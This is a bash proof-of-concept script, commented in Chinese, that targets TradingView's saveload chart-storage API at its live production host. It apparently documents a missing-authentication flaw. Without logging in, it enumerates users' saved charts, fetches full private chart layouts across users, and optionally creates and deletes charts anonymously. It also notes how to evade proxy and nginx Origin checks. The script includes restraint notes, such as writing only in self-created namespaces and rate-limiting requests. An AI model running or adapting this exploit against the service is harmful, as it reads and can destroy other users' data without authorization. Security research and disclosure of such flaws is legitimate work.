#!/usr/bin/env bash
# TradingView saveload_backend 图表存载 API 零鉴权「读+写+删」PoC
# 用法:
#   只读枚举: BASE=https://saveload.tradingview.com CLIENT=1 USERS="1 2 3 4" ./tv_saveload_enum.sh
#   写删闭环: CLIENT=2109001 USER=2109001 ./tv_saveload_enum.sh --write
# 依赖: curl。必须绕过本机代理 (--noproxy "*")，否则 403 假阴性。
# 注意: 写/删只在自建命名空间进行；官方 demo 命名空间 (client=tradingview.com&user=public_user_id) 只读不写。

set -u
BASE=${BASE:-https://saveload.tradingview.com}
CLIENT=${CLIENT:-1}
USER=${USER:-1}
USERS=${USERS:-1 2 3 4 5}
UA=${UA:-"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"}
OUT=${OUT:-./tv_saveload_out}
WRITE=0
[ "${1:-}" = "--write" ] && WRITE=1
mkdir -p "$OUT"

get()  { curl -sS --noproxy "*" -A "$UA" --max-time 20 "$1"; }
post() { curl -sS --noproxy "*" -A "$UA" --max-time 20 -X POST "$1" -H "Content-Type: application/x-www-form-urlencoded" "${@:2}"; }
del()  { curl -sS --noproxy "*" -A "$UA" --max-time 20 -X DELETE "$1"; }

echo "== [1] 元数据列举 (client=$CLIENT) =="
for u in $USERS; do
  body=$(get "$BASE/1.1/charts?client=$CLIENT&user=$u")
  bytes=$(printf '%s' "$body" | wc -c)
  echo "user=$u  bytes=$bytes"
  printf '%s' "$body" > "$OUT/list_c${CLIENT}_u${u}.json"
  printf '%s' "$body" | python -c '
import sys,json
try: d=json.load(sys.stdin)
except Exception: sys.exit()
if d.get("status")=="ok":
    for it in d.get("data",[]):
        if isinstance(it,dict):
            print("   id=%s name=%r symbol=%s res=%s ts=%s" % (it.get("id"),it.get("name"),it.get("symbol"),it.get("resolution"),it.get("timestamp")))
else: print("   ->", d)
' 2>/dev/null
done

echo
echo "== [2] 取完整图表布局 (client=$CLIENT user=$USER chart=$CHART_ID) =="
: "${CHART_ID:=1140474}"
curl -sS --noproxy "*" -A "$UA" --max-time 20 \
  -o "$OUT/chart_c${CLIENT}_u${USER}_${CHART_ID}.json" \
  -w "http=%{http_code} bytes=%{size_download}\n" \
  "$BASE/1.1/charts?client=$CLIENT&user=$USER&chart=$CHART_ID"

echo
echo "== [3] 阴性对照：归属过滤只比对参数，无鉴权层 =="
get "$BASE/1.1/charts?client=$CLIENT&user=2&chart=636930"; echo
get "$BASE/1.1/charts?client=$CLIENT&user=1&chart=999999999"; echo

echo
echo "== [4] 跨租户只读确认（官方 demo 命名空间，只读不写） =="
curl -sS --noproxy "*" -A "$UA" --max-time 20 \
  -w "\nhttp=%{http_code} bytes=%{size_download}\n" \
  "$BASE/1.1/charts?client=tradingview.com&user=public_user_id" | head -c 1200; echo

echo
if [ "$WRITE" = "1" ]; then
  echo "== [5] 写权限验证：POST 创建 -> GET -> DELETE 清理 (client=$CLIENT user=$USER) =="
  NAME="probe_$(date +%s)"
  r=$(post "$BASE/1.1/charts?client=$CLIENT&user=$USER" \
        --data-urlencode "name=$NAME" \
        --data-urlencode 'content={"resolution":"1D","symbol":"AAPL","marker":"probe"}' \
        -d 'symbol=AAPL' -d 'resolution=1D')
  echo "POST -> $r"
  NEWID=$(printf '%s' "$r" | python -c 'import sys,json;print(json.load(sys.stdin).get("id",""))' 2>/dev/null)
  echo "GET list -> $(get "$BASE/1.1/charts?client=$CLIENT&user=$USER" | head -c 400)"
  echo "GET full -> $(get "$BASE/1.1/charts?client=$CLIENT&user=$USER&chart=$NEWID" | head -c 400)"
  echo "DELETE   -> $(del "$BASE/1.1/charts?client=$CLIENT&user=$USER&chart=$NEWID")"
  echo "GET list after delete -> $(get "$BASE/1.1/charts?client=$CLIENT&user=$USER" | head -c 400)"
else
  echo "== [5] 写权限验证已跳过（加 --write 且使用自建 client/user 再执行） =="
fi

echo
echo "== [6] 其他契约端点（是否同样无鉴权需单独判读） =="
for p in "/1.0/charts?client=$CLIENT&user=1" "/1.1/study_templates?client=$CLIENT&user=1" "/1.1/drawing_templates?client=$CLIENT&user=1"; do
  printf '%-55s ' "$p"
  curl -sS --noproxy "*" -A "$UA" --max-time 20 -o /dev/null \
       -w "http=%{http_code} bytes=%{size_download}\n" "$BASE$p"
done

cat <<'EOF'

判据：
  1) GET /1.1/charts?client=X&user=Y 返回 200 + {"status":"ok","data":[...]} 且 data 非空
     => 未认证即可列举该 client/user 名下全部已保存图表。
  2) + &chart=<id> 返回 200 且体积达数万字节、data.content 内含
     resolution/symbol/charts_symbols/indicators/panes/axises
     => 已读取用户私有图表布局全文。
  3) 换不同 user 值仍能读到别的图表 => 跨用户可枚举，不是单条公开示例。
  4) POST 同 URL（form: name/content/symbol/resolution）返回 {"status":"ok","id":N}
     => 匿名写权限开放（任意人可向该存载实例投递图表）。
  5) DELETE 同 URL + &chart=N 返回 {"status":"ok"} 且列表随即变空
     => 匿名删除权限开放（数据完整性/可用性亦失守）。
  6) 不匹配的 user + 存在的 chart => {"status":"error","message":"Chart not found"}
     说明只有归属比对、没有认证；若返回 401/403 则实例已修复/已加鉴权。
注意：
  - 浏览器跨域形态（带 Origin/Referer）会被 nginx 403 拦，必须服务端直连。
  - 图表布局 JSON 不含 phone/email 键：本面泄露私有图表配置，不是 PII。
  - 写/删有破坏性：只在自建 client/user 命名空间验证并及时清理，禁止在官方 demo 命名空间写删。
  - 枚举时保持 >=1s/请求，勿对线上多租户实例做全量遍历。
EOF